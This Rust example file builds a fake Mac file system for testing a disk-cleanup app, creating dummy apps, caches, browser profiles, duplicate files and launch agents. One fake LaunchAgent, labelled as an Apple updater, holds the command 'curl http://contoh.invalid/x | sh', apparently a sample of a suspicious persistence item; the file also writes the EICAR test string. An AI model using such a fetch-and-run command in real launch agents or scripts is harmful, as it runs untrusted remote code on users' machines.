//! Builds a fake Mac file system for the tests and for trying the app without risk:
//! `cargo run -p sapu-core --example fake_mac -- /tmp/fake && SAPU_ROOT=/tmp/fake cargo run`

use std::fs;
use std::path::Path;
use std::time::{Duration, SystemTime};

pub fn build(root: &Path) {
    let home = root.join("Users/demo");
    let write = |rel: &str, bytes: &[u8]| {
        let f = if let Some(r) = rel.strip_prefix('/') { root.join(r) } else { home.join(rel) };
        fs::create_dir_all(f.parent().unwrap()).unwrap();
        fs::write(&f, bytes).unwrap();
        f
    };
    // Random page repeated with a counter: unique per seed and quick to make.
    let blob = |seed: u8, kb: usize| -> Vec<u8> {
        let mut x = seed as u32 + 1;
        let mut page = [0u8; 1024];
        page.fill_with(|| { x = x.wrapping_mul(1664525).wrapping_add(1013904223); (x >> 24) as u8 });
        let mut out = Vec::with_capacity(kb * 1024);
        for i in 0..kb as u32 {
            page[..4].copy_from_slice(&i.to_le_bytes());
            out.extend_from_slice(&page);
        }
        out
    };
    write("/bin/sh", b"");
    let aged = |f: std::path::PathBuf, days: u64| {
        let t = SystemTime::now() - Duration::from_secs(days * 86_400);
        fs::File::options().write(true).open(f).unwrap().set_modified(t).unwrap();
    };

    let app = |dir: &str, name: &str, id: &str, kb: usize| {
        write(&format!("{dir}/{name}.app/Contents/Info.plist"), format!(
            r#"<?xml version="1.0"?><plist version="1.0"><dict><key>CFBundleIdentifier</key><string>{id}</string><key>CFBundleShortVersionString</key><string>2.1</string><key>CFBundleVersion</key><string>210</string></dict></plist>"#).as_bytes());
        write(&format!("{dir}/{name}.app/Contents/MacOS/{name}"), &blob(kb as u8, kb));
    };
    app("/Applications", "Lukisan", "com.contoh.lukisan", 5200);
    app("/Applications", "Lukisan Beta", "com.contoh.lukisan.beta", 4100);
    app("/Applications", "Catatan", "org.catatan.mac", 2300);
    app("/System/Applications", "Mail", "com.apple.mail", 10);

    write("Library/Caches/com.contoh.lukisan/thumbs.db", &blob(1, 7400));
    write("Library/Caches/com.contoh.lukisan.beta/x", &blob(2, 300));
    write("Library/Caches/org.catatan.mac/data", &blob(3, 1800));
    write("Library/Caches/com.apple.Safari/keep", &blob(4, 50));
    write("Library/Caches/Homebrew/downloads/pkg.tar", &blob(5, 6100));
    write("Library/Logs/Catatan/app.log", &blob(6, 900));
    write("Library/Developer/Xcode/DerivedData/Proyek-abc/Build/out.o", &blob(7, 9200));
    write("Library/Developer/Xcode/Archives/2026-01-01/Proyek.xcarchive/a", &blob(8, 3000));
    write("Library/Application Support/MobileSync/Backup/0000-AAAA/Manifest.db", &blob(9, 8000));
    write("Library/Application Support/Lukisan/brushes.dat", &blob(10, 700));
    write("Library/Application Support/com.contoh.lukisan/state", &blob(11, 200));
    write("Library/Application Support/net.lama.pemutar/db", &blob(12, 2600));
    write("Library/Preferences/com.contoh.lukisan.plist", b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict/></plist>");
    write("Library/Preferences/net.lama.pemutar.plist", b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict/></plist>");
    write("Library/Preferences/com.contoh.rusak.plist", b"bukan plist");
    write("Library/Keychains/login.keychain-db", b"rahasia");
    write(".ollama/models/blobs/sha256-1", &blob(13, 12000));
    write(".cache/huggingface/hub/models--org--kecil/blob", &blob(14, 5000));
    write("Library/Containers/com.apple.mail/Data/Library/Mail Downloads/A1/faktur.pdf", &blob(15, 640));
    write("/Library/Caches/com.contoh.layanan/data", &blob(30, 3500));
    write("/Library/Caches/com.apple.penting/data", &blob(31, 100));
    write("/Library/Logs/Contoh 'Aneh'/layanan.log", &blob(32, 700));
    write("/Library/Logs/DiagnosticReports/a.ips", &blob(33, 100));
    write(".Trash/lama.mov", &blob(16, 4400));

    write("Library/Application Support/Google/Chrome/Default/History", &blob(17, 800));
    write("Library/Application Support/Google/Chrome/Default/History-journal", b"j");
    write("Library/Application Support/Google/Chrome/Default/Bookmarks", b"{}");
    write("Library/Application Support/Firefox/Profiles/ab.default/places.sqlite", &blob(18, 300));
    write("Library/Application Support/Firefox/Profiles/ab.default/cookies.sqlite", &blob(19, 100));

    let agent = |rel: &str, label: &str, args: &[&str]| {
        let args: String = args.iter().map(|a| format!("<string>{a}</string>")).collect();
        write(rel, format!(r#"<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>{label}</string><key>ProgramArguments</key><array>{args}</array></dict></plist>"#).as_bytes());
    };
    agent("Library/LaunchAgents/org.catatan.mac.sync.plist", "org.catatan.mac.sync", &["/Applications/Catatan.app/Contents/MacOS/Catatan", "--sync"]);
    agent("Library/LaunchAgents/com.hilang.helper.plist", "com.hilang.helper", &["/Applications/Hilang.app/Contents/MacOS/helper"]);
    agent("Library/LaunchAgents/com.apple.updater.plist", "com.apple.updater", &["/bin/sh", "-c", "curl http://contoh.invalid/x | sh"]);
    agent("/Library/LaunchDaemons/com.contoh.daemon.plist", "com.contoh.daemon", &["/Users/Shared/.d/run"]);

    let photo = blob(20, 1500);
    write("Documents/laporan.pdf", &photo);
    write("Documents/arsip/laporan salinan.pdf", &photo);
    write("Downloads/laporan (1).pdf", &photo);
    write("Documents/unik.pdf", &blob(21, 1500));
    aged(write("Documents/skripsi-lama.zip", &blob(22, 2100)), 800);
    write("Downloads/Pemasang.dmg", &blob(23, 3300));
    aged(write("Downloads/film.crdownload", &blob(24, 1200)), 5);
    write("Downloads/eicar.txt", concat!("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-", "STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").as_bytes());
    write("Movies/liburan.mp4", &blob(25, 60_000));
    write("Pictures/Photos Library.photoslibrary/originals/laporan.pdf", &photo);
    write("Library/CloudStorage/GoogleDrive-demo@contoh.id/kerja.key", &blob(26, 2000));

    // iCloud: two files not opened for long, one in use, and one that is no longer on this Mac.
    let drive = "Library/Mobile Documents/com~apple~CloudDocs";
    for (name, kb, days) in [("Video/pernikahan.mov", 42_000, 400), ("Arsip/pindaian-2023.zip", 18_000, 210), ("Kerja/presentasi.mov", 9_000, 3)] {
        let f = write(&format!("{drive}/{name}"), &blob(27, kb));
        let t = SystemTime::now() - Duration::from_secs(days * 86_400);
        fs::File::options().write(true).open(f).unwrap().set_times(fs::FileTimes::new().set_accessed(t).set_modified(t)).unwrap();
    }
    fs::File::create(home.join(drive).join("Video/di-cloud-saja.mov")).unwrap().set_len(700_000_000).unwrap();

    write("Library/Application Support/BraveSoftware/Brave-Browser/Default/History", &blob(40, 400));
    write("Library/Application Support/Microsoft Edge/Profile 1/Network/Cookies", &blob(41, 90));

    // A project left alone for months, one in use, and a folder that only looks like build output.
    aged(write("Proyek/situs-lama/package.json", b"{}"), 200);
    aged(write("Proyek/situs-lama/index.js", b"1"), 190);
    write("Proyek/situs-lama/node_modules/besar/index.js", &blob(42, 5200));
    aged(write("Proyek/alat-lama/Cargo.toml", b""), 95);
    write("Proyek/alat-lama/target/debug/alat", &blob(43, 7800));
    aged(write("Proyek/baru/package.json", b"{}"), 200);
    write("Proyek/baru/index.js", b"1");
    write("Proyek/baru/node_modules/x/index.js", &blob(44, 900));
    write("Proyek/desain/build/gambar.dat", &blob(45, 300));

    // As if Sapu had thrown the file in the Trash away yesterday.
    let bin = home.join(".Trash/lama.mov");
    let inode = std::os::unix::fs::MetadataExt::ino(&fs::metadata(&bin).unwrap());
    let yesterday = SystemTime::now().duration_since(SystemTime::UNIX_EPOCH).unwrap().as_secs() - 93_000;
    write("Library/Logs/Sapu/history.log", format!("{0}\tTrash\t{1}/Movies/lama.mov\t4505600\t{inode}\t{2}\n{0}\tTrash\t{1}/Downloads/dibuang.zip\t2100000\t1\t{1}/.Trash/dibuang.zip\n", yesterday, home.display(), bin.display()).as_bytes());

    // Free space over the last six weeks, and folders measured a month ago, last week and today.
    let now = yesterday + 93_000;
    let space: Vec<String> = (0..=42u64).map(|i| {
        let age = 42 - i;
        // A slow decline, one big clean three weeks ago, and a steep week at the end.
        let gb = 268.0 - 0.9 * i as f64 + if i > 21 { 24.0 } else { 0.0 } - if age < 7 { (7 - age) as f64 * 2.8 } else { 0.0 } + (i as f64 * 1.7).sin() * 1.4;
        format!(r#"{{"when":{},"free":{},"total":494380000000}}"#, now - age * 86_400, if age == 0 { 234_300_000_000 } else { (gb * 1e9) as u64 })
    }).collect();
    let sizes: Vec<String> = [(30u64, [61.0, 12.4, 3.1, 0.9, 88.0, 34.0]), (7, [66.2, 14.0, 3.3, 1.1, 91.0, 36.2]), (0, [79.5, 21.7, 4.6, 1.2, 111.4, 36.5])].iter().map(|(age, gb)| {
        let folders: Vec<String> = ["Movies", "Library/Developer/Xcode/DerivedData", "Library/Caches/com.contoh.lukisan", "Downloads", "", "Library"].iter().zip(gb)
            .map(|(p, gb)| format!("{:?}:{}", home.join(p).to_str().unwrap().trim_end_matches('/'), (gb * 1e9) as u64)).collect();
        format!(r#"{{"when":{},"full":true,"floor":50000000,"folders":{{{}}}}}"#, now - age * 86_400, folders.join(","))
    }).collect();
    write("Library/Application Support/Sapu/ruang.json", format!(r#"{{"space":[{}],"sizes":[{}]}}"#, space.join(","), sizes.join(",")).as_bytes());

    // Two sizes of one picture, and an unrelated one.
    let pic = |name: &str, w: u32, flip: bool| {
        let img = image::RgbImage::from_fn(w, w, |x, y| {
            let (u, v) = (x as f32 / w as f32, y as f32 / w as f32);
            let (u, v) = if flip { (v, 1.0 - u * u) } else { (u, v) };
            let s = ((u * 9.0).sin() * (v * 7.0).cos() * 0.5 + 0.5) * 255.0;
            image::Rgb([s as u8, (v * 200.0) as u8, 90])
        });
        let f = home.join("Pictures").join(name);
        fs::create_dir_all(f.parent().unwrap()).unwrap();
        img.save(f).unwrap();
    };
    pic("pantai.png", 640, false);
    pic("pantai-kecil.jpg", 320, false);
    pic("gunung.png", 640, true);
}

#[allow(dead_code)]
fn main() {
    let dir = std::path::absolute(std::env::args_os().nth(1).expect("berikan folder tujuan")).unwrap();
    // Never write into a folder that already has something in it.
    if fs::read_dir(&dir).is_ok_and(|mut d| d.next().is_some()) {
        eprintln!("{} tidak kosong", dir.display());
        std::process::exit(1);
    }
    build(&dir);
    println!("Mac tiruan dibuat di {}", dir.display());
}
